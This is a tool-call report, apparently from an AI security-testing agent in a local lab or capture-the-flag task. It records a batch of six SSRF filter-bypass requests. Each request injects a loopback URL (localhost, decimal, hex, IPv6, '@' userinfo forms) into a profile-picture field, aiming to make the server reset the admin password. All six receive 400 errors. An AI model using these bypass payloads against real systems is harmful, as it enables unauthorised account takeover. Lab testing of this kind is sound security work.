# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3MpbFwFYbIepukybzgrTtcLafIr
- **Identifier**: ssrf_bypass_batch

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: email=t1%40example.com&first_name=T&last_name=U&profile_picture_url={{params(url)}}
concurrent: 1
delay-seconds: 0
form: {}
fuzztag: true
headers:
    Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
https: auto
max-body-size: 300
max-requests: 6
method: POST
query: {}
redirect-times: 3
runtime_id: 0986168c-3aac-4885-9834-2f734cf1e859
timeout: 10
url: http://127.0.0.1:32822/profile
variables:
    url:
        - http://localhost:32822/reset_password?username=admin&newpassword=Pwned12345
        - http://2130706433:32822/reset_password?username=admin&newpassword=Pwned12345
        - http://[::1]:32822/reset_password?username=admin&newpassword=Pwned12345
        - http://0x7f000001:32822/reset_password?username=admin&newpassword=Pwned12345
        - http://127.1:32822/reset_password?username=admin&newpassword=Pwned12345
        - http://example.com@127.0.0.1:32822/reset_password?username=admin&newpassword=Pwned12345
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 23,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 143\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://localhost:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 425,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-24231283.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    },
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 18,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 144\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://2130706433:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 426,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1269930547.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    },
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 139\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://[::1]:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 421,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-929217992.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:35 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    },
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 22,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 144\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://0x7f000001:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 426,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-834140897.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    },
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 20,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 139\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://127.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 421,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2892947550.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    },
    {
      "artifact_error": null,
      "body_size": 167,
      "duration_ms": 25,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/profile",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /profile HTTP/1.1\r\nHost: 127.0.0.1:32822\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nCookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o\r\nContent-Length: 155\r\n\r\nemail=t1%40example.com\u0026first_name=T\u0026last_name=U\u0026profile_picture_url=http://example.com@127.0.0.1:32822/reset_password?username=admin\u0026newpassword=Pwned12345",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 437,
      "request_truncated": false,
      "response": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or proxy) sent a request that this server could not understand.\u003c/p\u003e\n",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4169242631.txt",
      "response_preview": "HTTP/1.1 400 BAD REQUEST\r\nServer: Werkzeug/3.0.6 Python/3.8.20\r\nDate: Mon, 30 Nov 2026 14:52:36 GMT\r\nContent-Type: text/html; charset=utf-8\r\nVary: Cookie\r\nConnection: close\r\nContent-Length: 167\r\n\r\n\u003c!doctype html\u003e\n\u003chtml lang=en\u003e\n\u003ctitle\u003e400 Bad Request\u003c/title\u003e\n\u003ch1\u003eBad Request\u003c/h1\u003e\n\u003cp\u003eThe browser (or p",
      "response_received": true,
      "response_size": 364,
      "response_truncated": false,
      "status_code": 400,
      "transport_error": null,
      "url": "http://127.0.0.1:32822/profile"
    }
  ],
  "mode": "multi",
  "output_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2770723769.txt",
  "request_completed_count": 6,
  "request_count": 6,
  "request_sent_count": 6,
  "response_received_count": 6,
  "status_code_distribution": {
    "400": 6
  },
  "transport_error_count": 0
}

OBSERVATIONS:
[info] === HTTP FuzzTag multi-packet test: 6 requests, concurrent=1 ===
[info] [1/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=23ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [2/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=18ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [3/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [4/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=22ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [5/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=20ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] [6/6] http://127.0.0.1:32822/profile -> status=400, body=167 bytes, duration=25ms, keyword=0, regexp=0 (valid=true), filtered=false, error=<nil>
[info] Results saved to: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-results-2770723769.txt
[info] === Batch Request Summary ===
Total: 6, Sent: 6, Responses: 6, Filtered: 0, Transport errors: 0
Status distribution: map[400:6]

--- Request #1 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 23ms
request #1 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 143

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://localhost:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-24231283.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:35 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

--- Request #2 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 18ms
request #2 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 144

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://2130706433:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1269930547.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:35 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

--- Request #3 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 20ms
request #3 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 139

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://[::1]:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-929217992.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:35 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

--- Request #4 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 22ms
request #4 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 144

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://0x7f000001:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-834140897.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:36 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

--- Request #5 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 20ms
request #5 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 139

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://127.1:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2892947550.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:36 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

--- Request #6 ---
URL: http://127.0.0.1:32822/profile
Path: /profile
HTTPS: false
Status: 400
Size: 167 bytes
Duration: 25ms
request #6 packet (preview):
POST /profile HTTP/1.1
Host: 127.0.0.1:32822
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VybmFtZSI6InRlc3RlcjEifQ.aw2Nkw.9ZWGHZgmdZ9M5goeDVNbnZdIk-o
Content-Length: 155

email=t1%40example.com&first_name=T&last_name=U&profile_picture_url=http://example.com@127.0.0.1:32822/reset_password?username=admin&newpassword=Pwned12345
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4169242631.txt
Response (truncated):
HTTP/1.1 400 BAD REQUEST
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Mon, 30 Nov 2026 14:52:36 GMT
Content-Type: text/html; charset=utf-8
Vary: Cookie
Connection: close
Content-Length: 167

<!doctype html>
<html lang=en>
<title>400 Bad Request</title>
<h1>Bad Request</h1>
<p>The browser (or p

=== Results Summary Table ===
Index | Path | Status | Size | Duration | Filter
1 | /profile | 400 | 167 | 23ms | 
2 | /profile | 400 | 167 | 18ms | 
3 | /profile | 400 | 167 | 20ms | 
4 | /profile | 400 | 167 | 22ms | 
5 | /profile | 400 | 167 | 20ms | 
6 | /profile | 400 | 167 | 25ms | 

[info] multi-packet summary: requests=6, sent=6, responses=6, filtered=0, errors=0, status=map[400:6]


ARTIFACT:
- combined: /home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/combined_output.txt
- result: /home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/combined_output.txt)
- [Stdout](/home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/stdout.txt)
- [Stderr](/home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/stderr.txt)
- [Result](/home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/result.json)
- [Manifest](/home/djx/Agent/Graduation project/.yakit-profile/aispace/25_session_20261130_09861/task_react-http12700132822your_goal_is_to-3Mpb0qz5/tool_calls/14_do_http_request_ssrf_bypass_batch/manifest.json)
